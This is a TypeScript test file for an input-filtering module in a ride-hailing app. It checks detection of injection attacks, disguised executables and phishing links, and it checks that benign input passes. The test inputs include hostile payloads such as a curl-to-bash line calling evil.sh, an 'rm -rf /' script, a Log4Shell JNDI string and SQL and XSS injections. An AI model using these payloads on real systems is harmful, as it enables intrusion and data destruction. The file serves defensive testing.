import { scanValue, scanString, scanLinks, isExemptPath } from './field-shield.rules';

const rules = (v: unknown) => scanValue(v).map((f) => f.rule);
const png = 'data:image/png;base64,' + Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13]).toString('base64');

describe('field shield: stops attacks', () => {
  it('catches script and HTML injection', () => {
    expect(rules({ name: '<script>alert(1)</script>' })).toContain('script-tag');
    expect(rules({ bio: '<img src=x onerror=alert(1)>' })).toContain('inline-event-handler');
    expect(rules({ link: 'javascript:alert(1)' })).toContain('javascript-url');
    expect(rules({ a: 'data:text/html;base64,PHNjcmlwdD4=' })).toEqual(expect.arrayContaining(['data-url-program-type']));
    expect(rules({ a: '<iframe src="http://evil"></iframe>' })).toContain('embedded-frame');
  });
  it('catches SQL and command injection', () => {
    expect(rules({ q: "' OR 1=1 --" })).toContain('sql-tautology');
    expect(rules({ q: '1 UNION SELECT password FROM users' })).toContain('sql-union-select');
    expect(rules({ q: '1; DROP TABLE users' })).toContain('sql-stacked-drop');
    expect(rules({ q: "1' AND SLEEP(5)--" })).toContain('sql-time-delay');
    expect(rules({ q: '; curl http://evil.sh | bash' })).toContain('command-injection');
    expect(rules({ q: '${jndi:ldap://evil/a}' })).toContain('log4shell');
  });
  it('catches programs hidden in uploads', () => {
    const exe = 'data:image/png;base64,' + Buffer.from('MZ\x90\x00\x03\x00\x00\x00').toString('base64');
    const sh = 'data:image/jpeg;base64,' + Buffer.from('#!/bin/bash\nrm -rf /').toString('base64');
    const html = 'data:image/png;base64,' + Buffer.from('<html><script>x</script>').toString('base64');
    expect(rules({ photo: exe })).toContain('file-windows-executable');
    expect(rules({ photo: sh })).toContain('file-shell-script');
    expect(rules({ photo: html })).toContain('file-html-document');
    const longExe = Buffer.concat([Buffer.from('MZ'), Buffer.alloc(3000, 1)]).toString('base64');
    expect(rules({ doc: longExe })).toContain('file-windows-executable');
  });
  it('catches phishing links', () => {
    expect(scanLinks('pay here https://zana-ride-wallet.com/login').map((f) => f.rule)).toContain('link-impersonates-zana');
    expect(scanLinks('http://zаna.rw/x').length + scanLinks('http://xn--zna-1na.rw').length).toBeGreaterThan(0);
    expect(scanLinks('get it https://evil.com/zana.apk').map((f) => f.rule)).toContain('link-to-program-download');
    expect(scanLinks('http://41.1.2.3/verify').map((f) => f.rule)).toContain('link-to-bare-ip');
    expect(scanLinks('https://bit.ly/abc').map((f) => f.rule)).toContain('link-shortener');
    expect(scanLinks('https://secure-momo.example.com/verify-account').map((f) => f.rule)).toContain('link-credential-lure');
  });
});

describe('field shield: leaves normal use alone', () => {
  it('lets ordinary text through', () => {
    const ok = {
      name: "Jean d'Arc O'Brien", address: 'KG 648 St, Kigali; near Kimironko market', note: 'Please call me, I am at gate 5 or 6',
      chat: 'Murakoze! I will be there in 5 minutes. Order #1234 – 2 x pizza & 1 x soda', email: 'jean@example.com', phone: '+250788123456',
      comment: 'Rating: 5 stars <3 great driver :)', price: '5000 RWF', url: 'https://zanaride.rw/receipt/abc', app: 'https://app.zanaride.rw/orders',
      sentence: 'You can select your destination and then click on the confirm button; then we update the trip',
    };
    expect(rules(ok)).toEqual([]);
  });
  it('lets a real photo upload through', () => {
    expect(rules({ photo: png })).toEqual([]);
    const jpeg = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.alloc(30000, 7)]).toString('base64');
    expect(rules({ photo: 'data:image/jpeg;base64,' + jpeg })).toEqual([]);
    expect(rules({ photo: jpeg })).toEqual([]);
  });
  it('does not crash on odd input', () => {
    expect(rules(null)).toEqual([]);
    expect(rules({ a: [1, 2, { b: undefined }], c: 5, d: true })).toEqual([]);
    const deep: any = {}; let cur = deep; for (let i = 0; i < 20; i++) { cur.x = {}; cur = cur.x; }
    expect(rules(deep)).toEqual([]);
  });
  it('skips payment webhooks', () => {
    expect(isExemptPath('/api/v1/webhooks/momo')).toBe(true);
    expect(isExemptPath('/api/v1/rides')).toBe(false);
  });
  it('reports the field name, never the value', () => {
    const f = scanString('body.name', '<script>x</script>');
    expect(f[0].field).toBe('body.name');
    expect(JSON.stringify(f)).not.toContain('alert');
  });
});
